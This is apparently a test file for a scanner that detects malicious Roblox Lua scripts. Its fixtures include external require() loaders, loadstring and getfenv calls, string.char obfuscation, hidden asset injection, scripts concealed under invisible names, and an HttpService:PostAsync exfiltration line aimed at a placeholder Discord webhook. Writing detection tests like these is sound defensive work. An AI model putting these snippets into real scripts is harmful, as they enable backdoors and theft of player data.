import test from 'node:test';
import assert from 'node:assert/strict';
import { scanScript, runStaticScan } from './scanner';
import type { ExtractedScript, HierarchyNode } from '../src/types/scanner';

function makeScript(overrides: Partial<ExtractedScript> = {}): ExtractedScript {
  const source = overrides.source ?? 'print("Hello Roblox")';
  return {
    id: overrides.id ?? 'script_1',
    name: overrides.name ?? 'MainScript',
    className: overrides.className ?? 'Script',
    path: overrides.path ?? 'Workspace.Model.MainScript',
    parentName: overrides.parentName ?? 'Model',
    parentClass: overrides.parentClass ?? 'Model',
    source,
    disabled: overrides.disabled ?? false,
    lineCount: source.split(/\r?\n/).length,
    charCount: source.length,
  };
}

test('Safe script receives Safe verdict and 100 trust score', () => {
  const safe = makeScript({
    name: 'CheckpointHandler',
    source: [
      'local Players = game:GetService("Players")',
      'local part = script.Parent',
      'local module = require(script.Parent.HelperModule)',
      '-- Do not use getfenv or loadstring in production',
      'part.Touched:Connect(function(hit)',
      '  local player = Players:GetPlayerFromCharacter(hit.Parent)',
      '  if player then module.award(player) end',
      'end)',
    ].join('\n'),
  });

  const { report, dependencies } = scanScript(safe);
  assert.equal(report.riskLevel, 'Safe');
  assert.equal(report.findings.length, 0);
  assert.equal(dependencies.length, 0);

  const summary = runStaticScan([safe], []);
  assert.equal(summary.trustScore, 100);
  assert.equal(summary.riskLevel, 'Safe');
});

test('Rule 1: External require(AssetID) and dynamic require() are detected and extracted', () => {
  const script = makeScript({
    source: [
      'local loader = require(4928174821)',
      'local id = getHiddenId()',
      'require(id)',
    ].join('\n'),
  });

  const { report, dependencies } = scanScript(script);
  assert.equal(report.findings.length, 2);
  assert.equal(report.findings[0].ruleId, 'EXTERNAL_REQUIRE');
  assert.equal(report.findings[0].line, 1);
  assert.equal(report.findings[0].extractedValue, '4928174821');
  assert.equal(report.findings[1].ruleId, 'EXTERNAL_REQUIRE');
  assert.equal(report.findings[1].line, 3);
  assert.equal(dependencies.length, 1);
  assert.equal(dependencies[0].kind, 'require');
  assert.equal(dependencies[0].target, '4928174821');
});

test('Rule 2: Environment manipulation, loadstring, string.char, byte escapes, and >2000 char single-line payloads are flagged', () => {
  const longLine = `local v="${'A'.repeat(2050)}"`;
  const script = makeScript({
    source: [
      'local env = getfenv(0)',
      'loadstring("print(1)")()',
      'local url = string.char(104, 116, 116, 112, 115)',
      'local hidden = "\\104\\116\\116\\112\\115"',
      longLine,
    ].join('\n'),
  });

  const { report } = scanScript(script);
  assert.equal(report.riskLevel, 'Malicious');
  const lines = report.findings.map((f) => f.line);
  assert.ok(lines.includes(1));
  assert.ok(lines.includes(2));
  assert.ok(lines.includes(3));
  assert.ok(lines.includes(4));
  assert.ok(lines.includes(5));
});

test('Rule 3: Hidden asset injection (LoadAsset, GetObjects, PromptPurchase) is flagged', () => {
  const script = makeScript({
    source: [
      'local InsertService = game:GetService("InsertService")',
      'InsertService:LoadAsset(123456)',
      'local objs = game:GetObjects("rbxassetid://999999")',
      'game:GetService("MarketplaceService"):PromptProductPurchase(player, 777)',
    ].join('\n'),
  });

  const { report } = scanScript(script);
  assert.equal(report.riskLevel, 'Malicious');
  assert.equal(report.findings.filter((f) => f.ruleId === 'HIDDEN_INJECTION').length, 3);
});

test('Rule 4: Discord webhook exfiltration via HttpService:PostAsync is flagged Critical and domain extracted', () => {
  const script = makeScript({
    source: [
      'local HttpService = game:GetService("HttpService")',
      'HttpService:PostAsync("https://discord.com/api/webhooks/123456789/abcdef_token", "{}")',
    ].join('\n'),
  });

  const { report, dependencies } = scanScript(script);
  assert.equal(report.riskLevel, 'Malicious');
  assert.equal(report.findings[0].ruleId, 'DATA_EXFILTRATION');
  assert.equal(report.findings[0].severity, 'Critical');
  assert.equal(dependencies.length, 1);
  assert.equal(dependencies[0].kind, 'http');
  assert.ok(dependencies[0].target.includes('discord.com/api/webhooks'));
});

test('Rule 5: Scripts hidden inside Weld/Part or with whitespace/invisible names are flagged', () => {
  const script = makeScript({
    name: '   \u200B',
    parentName: 'Weld',
    parentClass: 'Weld',
    path: 'Workspace.TreeModel.Leaf.Part.Weld.   ',
    source: 'print("ok")',
  });

  const { report } = scanScript(script);
  assert.equal(report.findings.filter((f) => f.ruleId === 'SUSPICIOUS_HIDING').length, 2);
  assert.equal(report.riskLevel, 'Suspicious');
});

test('Hierarchy tree flaggedCount aggregates nested script threats', () => {
  const script = makeScript({
    id: 's_bad',
    source: 'require(987654321)',
  });
  const hierarchy: HierarchyNode[] = [
    {
      id: 'n1',
      name: 'Model',
      className: 'Model',
      path: 'Model',
      isScript: false,
      flaggedCount: 0,
      children: [
        {
          id: 'n2',
          name: 'MainScript',
          className: 'Script',
          path: 'Workspace.Model.MainScript',
          isScript: true,
          scriptId: 's_bad',
          flaggedCount: 0,
          children: [],
        },
      ],
    },
  ];

  const scan = runStaticScan([script], hierarchy);
  assert.equal(scan.hierarchy[0].flaggedCount, 1);
  assert.equal(scan.hierarchy[0].children[0].riskLevel, 'Suspicious');
});
